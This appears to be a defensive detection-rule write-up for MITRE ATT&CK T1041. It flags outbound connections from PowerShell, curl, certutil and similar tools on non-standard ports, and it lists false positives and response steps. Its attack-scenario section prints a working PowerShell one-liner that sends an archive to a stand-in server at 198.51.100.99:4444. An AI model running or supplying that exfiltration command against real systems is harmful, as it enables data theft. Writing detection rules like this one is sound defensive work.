# T1041 — Exfiltration via Suspicious Process Outbound Connection

| Field | Value |
|-------|-------|
| **Technique** | [T1041](https://attack.mitre.org/techniques/T1041/) |
| **Tactic** | Exfiltration |
| **Severity** | High |
| **Author** | Sahil Singhi |
| **Status** | Experimental |
| **Log Source** | Sysmon EventID 3 (network_connection) |

## Detection Logic

This rule detects outbound network connections initiated by processes commonly used for data transfer (`powershell.exe`, `curl.exe`, `wget.exe`, `certutil.exe`, `bitsadmin.exe`, `ftp.exe`) on non-standard ports. The rule explicitly excludes common legitimate ports (53, 67, 68, 80, 123, 135, 137-139, 443, 445, 5985/5986) to focus on connections to unusual ports that could indicate data exfiltration over non-standard channels, bypassing simple port-based detection.

## Attack Scenario

An attacker uses PowerShell to exfiltrate a password-protected archive over a non-standard port (4444) to their C2/exfiltration server:
```powershell
powershell.exe -c "$data = [System.IO.File]::ReadAllBytes('C:\Windows\Temp\data_exfil.zip'); $client = New-Object System.Net.Sockets.TcpClient('198.51.100.99', 4444); $stream = $client.GetStream(); $stream.Write($data, 0, $data.Length); $client.Close()"
```
Sysmon EventID 3 captures `powershell.exe` initiating an outbound TCP connection to `198.51.100.99:4444`, which is not in the list of common legitimate ports.

## False Positives

- **PowerShell remoting on custom ports**: Some environments use non-standard WinRM ports. Identify and whitelist.
- **FTP on port 21**: The rule excludes common ports but ftp.exe connecting to port 21 is common and legitimate. If needed, add port 21 to the exclusion list.
- **Development tools**: Build systems downloading packages from non-standard repository ports (npm, pip, etc. on custom ports). Whitelist specific parent processes or destination IPs.
- **VPN/proxy clients**: Some VPN clients use unusual outbound ports. Whitelist by process name if needed.

## Response Actions

1. **Block the destination IP/port** at the perimeter firewall immediately.
2. **Terminate the transferring process** to stop ongoing exfiltration.
3. **Estimate data volume** exfiltrated from network flow data (NetFlow, firewall logs).
4. **Identify what data was transferred** by reviewing the process's file access history.
5. **Notify legal and compliance** if sensitive data (PII, PHI, financial records) was exfiltrated — breach notification requirements may apply.
6. **Preserve all evidence** for forensic investigation and potential legal proceedings.

## References

- [MITRE ATT&CK T1041](https://attack.mitre.org/techniques/T1041/)
- [Sysmon documentation](https://docs.microsoft.com/en-us/sysinternals/downloads/sysmon)
- [SigmaHQ: Suspicious outbound connection](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/network_connection/net_connection_win_susp_outbound_connection.yml)
